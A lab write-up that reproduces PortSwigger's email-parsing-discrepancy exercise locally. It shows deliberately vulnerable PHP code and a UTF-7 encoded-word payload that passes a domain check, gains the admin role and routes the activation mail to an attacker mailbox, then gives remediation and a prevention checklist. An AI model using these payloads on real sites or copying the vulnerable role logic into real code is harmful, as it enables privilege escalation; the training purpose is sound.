# Bypassing access controls using email address parsing discrepancies

## 1. Origin and objective

This local lab is based on the official [PortSwigger lab: Bypassing access controls using email address parsing discrepancies](https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-bypassing-access-controls-using-email-address-parsing-discrepancies) and the technique described in PortSwigger Research's [Splitting the Email Atom: Exploiting Parsers to Bypass Access Controls](https://portswigger.net/research/splitting-the-email-atom).

To solve the lab, you need to understand how different components can parse the same email address differently. The objective is to register an account, bypass the email-domain restriction, access the **Admin panel**, and delete the `carlos` account.

## 2. Build and start the lab

Open a terminal in the directory that contains the `docker-compose.yml` file for the `Business-Logic` topic and run:

```powershell
docker compose up --build -d
```

Open the lab at:

```text
http://localhost:8301
```

To stop the topic:

```powershell
docker compose down
```

The local [`/mailbox.php`](app/mailbox.php) endpoint simulates the Email client / Exploit Server used in the original lab. It only displays messages that the delivery parser routes to the simulated `local-exploit` mailbox.

## 3. Root cause

The vulnerability is caused by processing the same email address in different ways at different security boundaries:

```text
Registration validation -> reads the raw email
Authorization           -> checks the raw email
Email delivery          -> decodes UTF-7
```

Relevant source files:

- [`app/register.php`](app/register.php)
- [`app/common.php`](app/common.php)
- [`app/admin.php`](app/admin.php)
- [`app/delete.php`](app/delete.php)

### 3.1. Registration validation trusts the raw email

In [`app/register.php`](app/register.php), the application checks the domain using the original input string:

```php
elseif (
    !str_contains(
        strtolower($email),
        '@' . TRUSTED_DOMAIN
    )
) {
    $error =
        'Email domain must be ' . TRUSTED_DOMAIN;
}
```

The input is not canonicalized or parsed using one consistent email implementation before the security decision is made. An attacker can therefore submit a value that contains the trusted domain in its raw representation but is interpreted differently by another parser later in the flow.

### 3.2. Authorization assigns a role from attacker-controlled input

When the account is created, the role is derived directly from the submitted email address:

```php
$users[$username] = [
    'username' => $username,
    'password' => $password,
    'email'    => $email,
    'active'   => false,
    'role'     => trusted_registration($email)
        ? 'admin'
        : 'user',
    'token'    => $token,
];
```

The [`trusted_registration()`](app/common.php) function only performs a raw suffix check:

```php
function trusted_registration(string $raw): bool
{
    return str_ends_with(
        strtolower($raw),
        '@' . TRUSTED_DOMAIN
    );
}
```

This is the first authorization sink. If the raw input ends with `@ginandjuice.shop`, the newly created account is assigned the `admin` role, even if the delivery parser later interprets the address differently.

### 3.3. Email delivery uses a different parser

In [`app/common.php`](app/common.php), the delivery path applies a simplified UTF-7 decoder:

```php
function delivery_address(string $raw): string
{
    $pattern = '/^=\?utf-7\?q\?(.+?)\?=@'
        . preg_quote(TRUSTED_DOMAIN, '/')
        . '$/i';

    if (preg_match($pattern, $raw, $matches)) {
        return decode_utf7_q($matches[1]);
    }

    return $raw;
}
```

When the activation message is generated, the destination is no longer the raw input:

```php
$mail[] = [
    'to'         => delivery_address($email),
    'username'   => $username,
    'token'      => $token,
    'raw_email'  => $email,
];
```

The same input is therefore interpreted differently by each component:

| Component | Value being processed |
|---|---|
| Registration validation | Raw email input |
| Authorization | Raw email ending with the trusted domain |
| Delivery parser | Email after UTF-7 decoding |
| Email client | Address produced by the delivery parser |

### 3.4. Destructive sink

After the attacker obtains the `admin` role, [`admin.php`](app/admin.php) exposes the administrative action.

The deletion logic is in [`delete.php`](app/delete.php):

```php
if (
    $user
    && $user['role'] === 'admin'
    && $target === 'carlos'
    && isset($users[$target])
) {
    unset($users[$target]);
}
```

`unset($users[$target])` is the final destructive sink. The parser discrepancy causes an incorrect role assignment, and that incorrect role grants access to the account-deletion operation.

### 3.5. Data flow

```mermaid
flowchart LR
    A["Attacker email input"] --> B["Registration endpoint"]
    B --> C["Raw domain validation"]
    C -->|Ends with trusted domain| D["Assign admin role"]
    B --> E["Delivery parser"]
    E -->|Decode UTF-7| F["attacker@local-exploit"]
    F --> G["Local Email client"]
    G --> H["Activate account"]
    D --> I["Login"]
    I --> J["Admin panel"]
    J --> K["Delete carlos"]
```

## 4. Step-by-step reproduction

### Step 1 - Confirm the registration restriction

Try to register with:

```text
foo@exploit-server.net
```

This is not an exploit payload. It establishes the domain restriction enforced by the application.

The server returns:

```text
Email domain must be ginandjuice.shop
```

![Blocked untrusted domain](evidence/step-1-domain-blocked.png)

This confirms the first condition:

```text
The raw email must contain @ginandjuice.shop
```

### Step 2 - Confirm the trusted domain baseline

Try:

```text
foo@ginandjuice.shop
```

This payload creates a valid baseline before testing encoded representations. If the request is accepted, the trusted-domain validation has been satisfied.

![Trusted domain accepted](evidence/step-2-trusted-domain.png)

A normal trusted-domain address is not routed to the local exploit mailbox. Therefore, the next goal is to preserve the trusted suffix in the raw input while causing the delivery parser to produce a different destination.

### Step 3 - Test common encoded-word formats

First try an ISO-8859-1 encoded word:

```text
=?iso-8859-1?q?=61=62=63?=foo@ginandjuice.shop
```

This tests whether the filter recognizes a common encoded-email format. The sequence below represents the local part `abc`:

```text
=61=62=63
```

The application responds:

```text
Registration blocked for security reasons.
```

Next try UTF-8 encoded-word syntax:

```text
=?utf-8?q?=61=62=63?=foo@ginandjuice.shop
```

This is also blocked.

![Encoded-word payload blocked](evidence/step-3-encoded-blocked.png)

This shows that the filter detects some common encodings, but it does not prove that every encoding is blocked.

### Step 4 - Test UTF-7

Try:

```text
=?utf-7?q?&AGEAYgBj-?=foo@ginandjuice.shop
```

UTF-7 is tested because the previous ISO-8859-1 and UTF-8 forms were blocked. The goal is to determine whether the validation filter and the delivery parser support the same set of encodings:

```text
The filter does not recognize UTF-7.
The delivery parser can still decode UTF-7.
```

The request is accepted.

![UTF-7 payload accepted](evidence/step-4-utf7-accepted.png)

In this local implementation, `decode_utf7_q()` handles the UTF-7 fragments required by the lab.

### Step 5 - Build the final exploit payload

The final payload is:

```text
=?utf-7?q?attacker&AEA-local-exploit&ACA-?=@ginandjuice.shop
```

It must satisfy two conditions at the same time.

#### Condition 1 - Pass authorization

The ending below remains visible in the raw input:

```text
@ginandjuice.shop
```

Therefore, it satisfies the vulnerable authorization check:

```php
str_ends_with(
    strtolower($raw),
    '@ginandjuice.shop'
)
```

The account is consequently assigned the `admin` role.

#### Condition 2 - Route the activation email to the attacker mailbox

The fragment below is decoded by the local delivery parser into the `@` character:

```text
&AEA-
```

As a result:

```text
attacker&AEA-local-exploit
```

becomes:

```text
attacker@local-exploit
```

Payload breakdown:

| Fragment | Purpose |
|---|---|
| `attacker` | Name of the attacker-controlled mailbox |
| `&AEA-` | Decodes to `@` in the local UTF-7 implementation |
| `local-exploit` | Simulated Exploit Server mailbox |
| `&ACA-` | Preserves the encoded-word structure required by the payload |
| `@ginandjuice.shop` | Trusted suffix used to pass the authorization check |

![Final payload accepted](evidence/step-5-final-payload.png)

This screenshot proves that the final email payload passed registration. The username shown in that request is not the source of the vulnerability; the parser discrepancy is in the email value. The complete flow below uses the account `wiener` with the password `peter`.

If you submit only:

```text
attacker@local-exploit
```

the trusted-domain requirement is missing and registration is rejected.

If you submit only:

```text
attacker@ginandjuice.shop
```

the trusted-domain check passes, but the activation email is not delivered to the local exploit mailbox.

The final payload combines both requirements.

### Step 6 - Receive the activation link

Register with:

```text
Username: wiener
Email: =?utf-7?q?attacker&AEA-local-exploit&ACA-?=@ginandjuice.shop
Password: peter
```

After registration, open:

```text
http://localhost:8301/mailbox.php
```

The Email client displays:

```text
To: attacker@local-exploit
Subject: Confirm your account
Activate wiener
```

![Local Email client receiving the activation link](evidence/step-6-email-client.png)

Select **Activate wiener** to activate the account.

### Step 7 - Access the Admin panel

Log in with:

```text
Username: wiener
Password: peter
```

Then open the **Admin panel**.

![Admin panel showing wiener as administrator](evidence/step-7-admin-panel.png)

The account is treated as an administrator because the role was assigned from the raw email before the delivery parser decoded the address.

### Step 8 - Delete Carlos

In the Admin panel, select **Delete user** for `carlos`.

The request reaches the destructive sink:

```php
unset($users[$target]);
```

After the operation succeeds, the application displays:

```text
Lab solved - Carlos has been deleted.
```

## 5. Secure reference and remediation

The secure reference implementation is available at [`secure-reference/register.php`](secure-reference/register.php).

The application should parse and canonicalize the email address exactly once:

```php
function canonicalize_company_email(string $email): ?string
{
    $email = trim($email);

    if (preg_match('/[\r\n\x00]/', $email)) {
        return null;
    }

    if (!filter_var($email, FILTER_VALIDATE_EMAIL)) {
        return null;
    }

    [$local, $domain] = explode('@', $email, 2);

    if (strtolower($domain) !== 'ginandjuice.shop') {
        return null;
    }

    return $local . '@ginandjuice.shop';
}
```

Only the canonical value should be used for validation, storage, and delivery:

```php
$canonical = canonicalize_company_email($inputEmail);

if ($canonical === null) {
    http_response_code(400);
    exit('Rejected email address');
}
```

Do not assign an administrator role from a raw user-controlled email address:

```php
$role = str_ends_with(
    $rawEmail,
    '@ginandjuice.shop'
)
    ? 'admin'
    : 'user';
```

The role should instead be determined by a separate server-side authorization policy:

```php
$role = 'user';
```

## 6. Prevention checklist

- Use one consistent email parser for validation, storage, delivery, and authorization.
- Canonicalize the email address before making security decisions.
- Do not grant the administrator role solely because of a user-supplied email address.
- Do not use raw substring or suffix checks as the authorization policy.
- Reject encoded-word formats that are not required by the application.
- Test UTF-7, UTF-8, ISO-8859-1, quoted local parts, whitespace, and Unicode normalization.
- Separate email verification from authorization policy.
